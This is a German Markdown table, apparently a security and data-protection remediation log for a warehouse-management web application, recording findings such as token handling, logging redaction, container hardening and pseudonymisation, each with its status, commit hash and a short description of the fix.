| #79 Kein Anmeldeprotokoll | **teilweise** 2026-09-25 in `51c37e68` — Logger `wawi.anmeldung` (Erfolg, Fehlversuch, Sperre, Passwort), datensparsam. **Offen:** Caddy-Zugriffslog mit Filter, Aufbewahrungsfrist (Abschnitt C) |
| #122 Nummer vor den Prüfungen | **erledigt** 2026-09-25 in `5e0e3579` — auch in Einkaufsanfrage → Bestellung und Sammelangebot; Sucher über alle Routen |
| #126 Belegjahr aus UTC | **erledigt** 2026-09-25 in `9561ed25` — `numbering.belegjahr()` (UTC + 1 h) |
| #129 Übergabe ohne Bedingung | **erledigt** 2026-09-25 in `348248dd` — Filter auf die gelesene Planung, Fehler je Position abgefangen |
| #97 Download-Token-Kette | **erledigt** 2026-09-25 in `f4bf0b72` — Token nur für GET/HEAD, kein Token für `/api/auth/` |
| #98 X-Forwarded-For vor request.client | **erledigt** 2026-09-25 in `33fa5470` — Header nur mit `TRUST_FORWARDED_FOR` |
| #100 bulk-delete unter can_create | **erledigt** 2026-09-25 in `e5b4ca4c` — POST auf `…/delete`/`…-delete` gilt als Löschen |
| #102 bcrypt kürzt bei 72 Byte | **erledigt** 2026-09-25 in `c01fed69` — `passwort_fehler`: 12 Zeichen bis 72 Byte; Login kürzt ausdrücklich |
| #125 Worker beim Herunterfahren | **erledigt** 2026-09-25 in `9a3365d6` — Worker abbrechen und abwarten, dann Client schließen |
| #127 Lieferadresse ohne Modell | **erledigt** 2026-09-25 in `a075a6e7` — `DeliveryAddressCreate` + `Address`, Pflichtfelder nicht leer |
| #84 + #110 Frachtdokumente, Pfad aus der DB | **erledigt** 2026-09-25 in `1181627e` — Dateien gehen mit der Fracht, `pfad_im_verzeichnis`/`datei_entfernen`, `cleanup_freight_docs` für den Altbestand |
| #83 Empfängeradresse nach Löschung | **erledigt** 2026-09-25 in `098d90c4` — Protokoll auf `…@domain` gekürzt, Laufzettel-Adressen entfernt |
| #124 Bedingung Frontend ↔ Backend | **erledigt** 2026-09-25 in `07eeed84` — `conditionText` ↔ `bedingungs_text`, Spiegeltest über Node |
| #112 E-Mail-Anlagen über 16 MB | **erledigt** 2026-09-25 in `ce09e72b` — `MAX_ANLAGE_BYTES` 10 MB vor dem Dekodieren, Größe aus den Daten |
| #123 Fingerprint Frontend ↔ Backend | **erledigt** 2026-09-25 in `3e65dad3` — Browser baut denselben Text wie `variant_property_string`, Hashes unverändert; Entscheidungsregel offen |
| #123 Nachtrag | **erledigt** 2026-09-25 in `e4d5cecc` — Entscheidungsregel wie `_is_same_item`, Import übernimmt Verbund/Optik/Motiv, deutsches Dezimalkomma |
| #115 + #116 Auskunft mit Daten Dritter | **erledigt** 2026-09-25 in `ef9f079d` — `MITARBEITERANGABEN` aus Kunden-/Lieferantenauskunft, Provision ohne Satz/Betrag/Vertreter |
| #117 Schmückungen, Alt-Produktionsplan | **erledigt** 2026-09-25 in `bf5721e0` — in Auskunft (Kunde, Mitarbeiter), Schmückungen gehen beim Löschen ganz, kein Klarname mehr gespeichert |
| #113 Adressen und Webhook-Antworten im Log | **erledigt** 2026-09-25 in `fd9e003f` — `nur_domain` im Versandlog, Webhook nur Status und Länge |
| #137 Stille except-Blöcke | **erledigt** 2026-09-25 in `80d6ab37` — Template-Ladefehler im Log, nackte `except:` gezielt, Sucher |
| #109 Kundendatei-Typ vom Client | **erledigt** 2026-09-25 in `b11f966d` — Typ aus der Endung beim Speichern und beim Download, `nosniff` |
| #53 PyJWT 2.10.1 | **erledigt** 2026-09-25 in `7c474a96` — PyJWT 2.15.0, `crit` wird geprüft |
| #111 + #52 Logo ungeprüft, Pillow 11.3 | **erledigt** 2026-09-25 in `6e45c61d` — `pruefe_logo_data`/`pruefe_logo_url`, Pillow 12.3.0 |
| #55 + #56 lxml, urllib3, requests | **erledigt** 2026-09-25 in `1301133a` — lxml 6.1.3, urllib3 2.8.0, requests 2.34.2 |
| #51 WeasyPrint 66 | **erledigt** 2026-09-25 in `4f7bd273` — WeasyPrint 68.1, XMP-Wrapper versionsfest, Fetcher über `URLFetcher` ohne Weiterleitungen |
| #118 set-password auf gelöschtes Konto | **erledigt** 2026-09-25 in `185bb3bc` — `assert_nicht_pseudonymisiert` auch in `set-password` |
| #108 Sicherheits-Header nur in Caddy | **erledigt** 2026-09-25 in `2e6becd3` — Middleware im Backend, `add_header` in nginx, Gleichlauf per Test |
| #105 API-Doku öffentlich | **erledigt** 2026-09-25 in `90032ee4` — nur mit `API_DOCS=1`, im Dev-Stack gesetzt |
| #114 Token und Stammdaten in der Konsole | **erledigt** 2026-09-25 in `54e6374d` — `schwaerzeToken` im apiClient, `console.log` des Lieferanten entfernt |
| #138 Leere catch-Zweige im Frontend | **erledigt** 2026-09-25 in `1b71cb9a` — `ladefehler(toast, …)` an sieben Stellen, Sucher |
| #134 README: Adminrechte per updateMany | **erledigt** 2026-09-25 in `e21ef066` — Einzeiler gestrichen, Weg über die Oberfläche bzw. `create_admin`, Sucher |
| #113 Nachtrag Tests | **erledigt** 2026-09-25 in `f534d0c6` — `test_fehlermeldungen` folgt der Log-Regel von #113 |
| #85 Handelsvertreter hart gelöscht | **erledigt** 2026-09-25 in `30cac5b9` — `loesche_geschaeftspartner` mit `auskunft.PARTNER`, `partner_pseudonym` (Kontaktdaten weg, Name/Anschrift bleiben), 409 bei PUT und neuer Provision, Liste mit `?geloescht=true`; Sucher + 3 API-Abläufe, alt 8/10 rot. Offen: Freitext `customers.sales_representative` |
| #90 Mitarbeiter-Pseudonymisierung ohne Altbelege | **erledigt** 2026-09-25 in `10e604bf` — `adressen_durch_kennung` über `auskunft.MITARBEITER` (Adresse → ID, `user_email` → `user_id`, Klarnamen neben der Kennung weg), Auskunft sucht auch `audit_log.user_id`/`outgoing_status_history.changed_by`; Wegwerf-DB-Tests, alt 6/8 rot, 3 Mutationen. Offen: Namen als `created_by`/`user` an Lagerpositionen und -bewegungen, Freitexte |
| #107 DB-Passwort in der Prozessliste | **erledigt** 2026-09-25 in `859a3de0` — `deploy/mongo-zugang.sh`: `mongo_werkzeug` (`--config` aus 0600-Datei im Container), `mongo_js` (`process.env`), Passwort auf dem Wirt nur in der Umgebung; Sucher, docker-Attrappe, echter Lauf gegen Wegwerf-`mongo:8.0` inkl. Prozessliste mit Gegenprobe. Offen: Handbefehle in den READMEs; auf dem Server einmal sichern + Probe |
| #135 Probe-DB bleibt nach der Übung liegen | **erledigt** 2026-09-25 in `c7fc9b6c` — Falle `probe_verwerfen` in `restore.sh` (auch bei Abbruch), `--behalten`, Abbruch bei `RESTORE_PROBE_DB == DB_NAME`; Test fährt das echte Skript gegen Wegwerf-`mongo:8.0`, alt 4/4 rot. Offen (Betreiber): alte `business_central_probe` einmal entfernen |
| #132 Tote Felder in DashboardStats | **erledigt** 2026-09-25 in `53e6458d` — vier Felder entfernt, AST-Test hält Modell und `routes/dashboard.py` aneinander; alt rot, `GET /dashboard` 14 → 10 Felder |
| #141 (neu, mittel, D) Lagerpositionen mit Klarnamen statt Nutzer-ID | **erledigt** 2026-09-25 in `dc75025b` — Befund: `packing_items.created_by`, `stock_movements[].user`, `stock_picks[].picked_by` trugen `nutzer_label`; Auskunft/Löschen fanden sie nicht. Fix: `user_id` in den Diensten, `user_name` beim Lesen, Fundstellen in `auskunft.MITARBEITER`, `migrate_nutzer_namen` (nur eindeutige Namen); alt 6/7 rot. Offen: Migration auf dem Server |
| #131 Dashboard ohne Rechteprüfung | **erledigt** 2026-09-25 in `86427b32` — `dashboard.KENNZAHLEN` (Kennzahl → Leserecht), Berechnung nur mit Recht, fehlende Felder fehlen in der Antwort, `Dashboard.js` zeigt nur gelieferte Kacheln; API-Test mit Mitarbeiter ohne Recht / nur Buchhaltung / Admin, alt 7 rot |
| #95 „Kunde inaktiv" ohne Wirkung | **erledigt** 2026-09-25 in `339251a9` — `loeschen.assert_kunde_aktiv` (409) an sieben Neuanlagen vor der Nummer und in `versand.erlaubte_adressen`; bestehende Vorgänge laufen weiter; Auswahlfelder über `utils/kundenAuswahl`, Liste bleibt vollständig; Sucher, Wegwerf-DB, API, alt 17 rot |
| #92 Rest: Längengrenzen | **erledigt** 2026-09-25 in `10bb35ca` — zentral in `utils/strenges_json.rumpf_fehler`: Text > 20.000 Zeichen und Tiefe > 32 → 422 mit Feldpfad, Base64-Dateifelder ausgenommen; erfasst auch dict-Endpunkte. Alt: 5-MB-Notiz bis zum Endpunkt, neu 422. Offen: Echtdaten einmal auf Texte > 20.000 prüfen. Caddy-Grenzen seit `791d518f` |
| #106 Container ohne Härtung | **erledigt** 2026-09-25 in `3ec917f2` — Backend-Image zweistufig (kein Compiler/curl, 906 → 441 MB, Healthcheck über Python), alle Dienste `no-new-privileges` + `cap_drop: ALL` mit minimalem `cap_add`, Mongo/Backend/Frontend `read_only` + tmpfs; lokal gehärtet gestartet (healthy, PDF, DB-Schreiben), Anleitung ohne `docker cp`. Offen: Caddy lokal ungetestet, ohne `read_only`; auf dem Server prüfen |
| #119 Anwendung als Mongo-Administrator | **erledigt** 2026-09-25 in `9116401e` — `wawi_app` mit `readWrite` auf `DB_NAME` über `deploy/mongo-app-nutzer.sh` (idempotent, Passwort nur über Umgebung), Compose verlangt `MONGO_APP_PASSWORD`; echtes Backend als `wawi_app` gegen Wegwerf-Mongo gestartet, fremde DB/createUser abgelehnt. Offen (Betreiber): einmalig Variable setzen und Skript laufen lassen |
| #107 Nachtrag: Anleitungen | **erledigt** 2026-09-25 in `b1c54b69` — README-Docker und README-Server 7 ohne Passwort-Argument (`mongosh` fragt, Sicherung über `mongo-zugang.sh`), falsches Backup-Skript durch Verweis ersetzt; Sucher über alle Markdown-Codeblöcke, gegen alte Doku 6 Treffer |
| Backlog: `@app.on_event` → `lifespan` | **erledigt** 2026-09-25 in `5df5d7ea` — `server.lifespan` ruft `startup_event`/`shutdown_event`; echter Lauf gegen Wegwerf-DB (Start, Worker, sauberes Ende, keine Warnung), alt 4 rot |
| #79 Rest: Caddy-Zugriffslog / #106 Rest: Caddy read_only | **erledigt** 2026-09-25 in `ab985b6e` — Zugriffslog nach stdout mit Filter (`token` → ENTFERNT, Authorization/Cookie weg), Caddy `read_only` + tmpfs; mit echtem `caddy:2-alpine` v2.11.4 validiert und gehärtet gestartet, Log ohne Geheimnisse; gegen alte Konfiguration 3 rot. Offen (Betreiber): Aufbewahrungsfrist |
| #120 Versandprotokoll ohne Frist | **erledigt** 2026-09-25 in `260d9f30` — Mechanismus: `SENT_EMAILS_AUFBEWAHRUNG_TAGE` → ablaufender Index `sent_email_frist` auf `sent_at` (anlegen/ändern/entfernen beim Start, als `wawi_app` ohne `collMod`), leer = unbegrenzt wie bisher, Unsinn hält den Start an; echtes Löschen im Test nachgewiesen, alt kein Index. Offen (Betreiber): Frist festlegen und in `server.env` eintragen |
| #121 Impressum/Datenschutz mit Entwicklerdaten | **erledigt** 2026-09-25 in `7a8e02c4` — `GET /api/public/imprint` (ohne Login, Positivliste `OEFFENTLICHE_FELDER`) liefert Betreiber aus den Firmendaten, eingerichtete Empfänger aus `auskunft.EMPFAENGER` (+ `sitz`, `EMPFAENGER_SCHALTER`) und die Protokollfrist; Seiten und Startseiten-Kontakt lesen es, Erklärung beschreibt das tatsächliche Verhalten (keine Cookies, keine Registrierung); Test gegen Wegwerf-DB (keine IBAN/Steuernummer in der Antwort), alt 14 Altstellen. Offen (Betreiber): Firmendaten vollständig pflegen, Wortlaut rechtlich prüfen, Hoster benennen |
| #85 Rest / #48: Vertreter am Kunden als Name | **erledigt** 2026-09-25 in `a8dca830` — `customers.sales_representative` trägt die Partner-ID (oder „ICH“), Name beim Lesen als `sales_representative_name`; Prüfung beim Speichern (Freitext 422, gesperrter Partner 409, unveränderter Altwert erlaubt); Partner-Löschen leert die Kunden; Maske speichert `p.id`; `migrate_vertreter_ids` (nur eindeutige Namen); alt 9/9 rot, A/B elf Suiten ohne Abweichung. Offen (Betreiber): Migration mit `--dry-run`, dann echt |
| Backlog: halbfertige Übersetzungen der Verkaufsanfrage | **erledigt** 2026-09-25 in `6495b317` — vier Endpunkte `/sales-inquiries/{id}/translations` und die Modelle entfernt (niemand las die Daten; Freitext ohne Auskunft, verwaist beim Löschen); Reset leert `inquiry_translations` weiter; Sucher + API-Probe, alt 4 rot, A/B ohne Abweichung |
| #104 Ungenutzte Pakete im Laufzeit-Image | **erledigt** 2026-09-16 in `253be521` — `requirements.txt` von 96 auf 43 Einträge (nur Laufzeit, fest gepinnt), Test- und Lintwerkzeuge in `requirements-dev.txt`, das `Dockerfile` installiert nur die erste; bei der Nachprüfung am 2026-09-24 bestätigt, Vermerk hier nachgetragen |
| #133 Make.com-Adresse in `test_reports/` | **erledigt** 2026-09-16 in `253be521` — `test_reports/` nicht mehr versioniert, im aktuellen Stand keine Webhook-Adresse; in der Historie bleibt sie, ist aber seit dem 2026-09-10 tot. Vermerk nachgetragen |
| #136 Volumes unverschlüsselt | **offen (Betreiber)** — Verschlüsselung im Ruhezustand ist Sache des Wirtssystems bzw. Hosters (LUKS, verschlüsselte Volumes). Die Sicherungen sind verschlüsselt (#37). Im Code nichts zu tun |
| #90 Rest: Klarname an Kundendateien | **erledigt** 2026-09-25 in `07cec353` — `store_customer_file` speichert nur `uploaded_by`, Name beim Lesen über `mit_namen` (Upload, Kopie, Abruf, Liste); `migrate_kundendatei_namen` für den Altbestand; alt 4/4 rot, A/B ohne Abweichung. Offen (Betreiber): Migration laufen lassen |
| Partner-Auskunft ohne betreute Kunden | **erledigt** 2026-09-25 in `e47653c2` — `auskunft.PARTNER` + `customers` (nur Nummer/Firma), neues `Fundstelle.verweis` hält sie aus Sperre und Bereinigung beim Löschen heraus; alt 4/4 rot, A/B ohne Abweichung |
| #90 Rest: Mitarbeitername im Freitext | **erledigt** 2026-09-25 in `c07af1d6` — `loeschen.namen_im_freitext` ersetzt „durch <Name/Adresse>“ in `packing_items.warehouse_notes` (Wortgrenze, bedingtes Schreiben) beim Pseudonymisieren; Sucher hält alle Schreibstellen gegen `FREITEXT_MIT_NAMEN`; alt 3/3 rot, A/B ohne Abweichung. Grenze: frühere Namen |
| Dashboard-Ladefehler nur in der Konsole | **erledigt** 2026-09-25 in `05749abb` — Toast über `ladefehler`, Hinweis mit „Erneut laden“, eigener Satz ohne Kennzahlen; Sucher, alt 3/4 rot, Build grün |
| Backlog: fünf gleiche Ordnerverwaltungen | **erledigt** 2026-09-25 in `815c8c84` — `helpers/folders.ordner_routen` + `Ordnerart` hängt die 20 Endpunkte an die Fachrouter, Modelle erben von `OrdnerBasis`; API-Vertrag (OpenAPI + Wächter) vorher/nachher identisch, 22 Verhaltenstests auf alt und neu grün, A/B 29 Suiten ohne Abweichung |
| Nebenbefund: doppelte Produktionsplan-Routen | **erledigt** 2026-09-25 in `00f94232` — drei verdeckte und zwei ungenutzte Routen aus `settings.py` entfernt, Suche nach `purchase.py` (vorher 403 für Einkäufer ohne Einstellungsrechte); Sucher gegen doppelte/verdeckte Routen in der ganzen App; alt 4/5 rot, A/B ohne Abweichung |
| Backlog: zweiter Testordner `tests/` | **erledigt** 2026-09-25 in `11ae0d90` — Ordner gelöscht (22 von 91 Tests rot gegen entfernte Endpunkte/Felder, feste Sandbox-IDs); Duplikaterkennung am Artikel-Endpunkt als `backend/tests/test_variante_doppelt_api.py` überführt (9 Tests, alt und neu grün, Gegenprobe mit ausgeschalteter Erkennung 2 rot) |
| #58 Frontend-Toolchain (Rest) | **erledigt** 2026-09-25 in `0d50c3a8` — Vite 8.3.1 statt `react-scripts`/CRACO, Vertrag gehalten (`REACT_APP_BACKEND_URL`, `build/`, keine Source Maps, JSX in `.js` über Plugin `jsxInJs`); `yarn audit` 56 → 0, Lockfile 10.884 → 3.512 Zeilen, CSS mit denselben 689 Klassen, Container-Probe und Browsertest der öffentlichen Seiten ohne Befund. Offen: angemeldete Seiten nach dem Laden durchklicken |
| Nachtrag: `$regex`-Sucher | **erledigt** 2026-09-25 in `69112885` — `namen_im_freitext` baut den Vorfilter zeilenweise mit `re.escape`; Sucher #27 wieder grün (war seit `c07af1d6` rot, im ersten CI-Probelauf aufgefallen) |
| Nebenbefund: Test mit fester Mongo-Adresse | **erledigt** 2026-09-25 in `ebdc123b` — `test_warehouse_palette_grouping` schrieb nach `localhost:27017` (lokal die Dev-Mongo, nur deren Passwort hielt es auf); jetzt `MONGO_URL`/`DB_NAME` aus der Umgebung. Test inhaltlich veraltet; neu gebaut 2026-09-28 in `b5fb6589` |
| Backlog: keine Frontend-Tests | **erledigt** 2026-09-25 in `9d01a306` — Vitest 5 mit happy-dom und Testing Library, 32 Tests (apiClient, quoteTotals, kundenAuswahl, useTableSort, Dashboard); Gegenprobe mit vier eingebauten Fehlern: alle gefunden |
| Backlog: keine CI | **erledigt** 2026-09-25 in `9afe4fcb` — GitHub Actions: komplette Backend-Suite gegen frisches Backend + leere Mongo, Frontend (Lint, Vitest, Build, keine Maps), Abhängigkeitsprüfung zur Information; 205 bekannte Altlasten in `bekannt_rot.txt`, in der CI abgewählt, Liste darf nur schrumpfen |
| Nachtrag: die 205 Altlasten | **erledigt** 2026-09-28 in `238f9609`, `8943499a`, `ad81c296`, `b5fb6589` — in vier Bereichen umgebaut (eigene Testdaten über `tests/_testdaten.py`) oder, wo abgedeckt, entfernt; die Abwahlliste ist weg, alle 46 Dateien auf leerer Datenbank grün (373 bestanden) |
| Nebenbefund: Tests verschickten Post | **erledigt** 2026-09-28 in `1e2bc8b2` — drei Tests riefen `send-email` als Admin mit Empfänger auf; entschärft, `test_tests_versenden_nicht.py` sucht danach |
| #142 (neu, hoch, K) Versand setzt jeden Beleg auf „versendet“ zurück | **erledigt** 2026-10-12 in `96fcbaa5` — `versand.markiere_versendet`: `sent_at` immer, Status nur aus einem Entwurf (`VERSAND_HEBT`), Bedingung im Filter; Bestellung behält ihren Status. 26 Tests (17 Statusfälle und die Reparatur gegen echte MongoDB, Sucher), Gegenprobe alt 14 rot, A/B über die volle Suite ohne Abweichung. **Offen beim Betreiber:** `repair_versandstatus` nach dem Update auf dem Server (README 8b) |
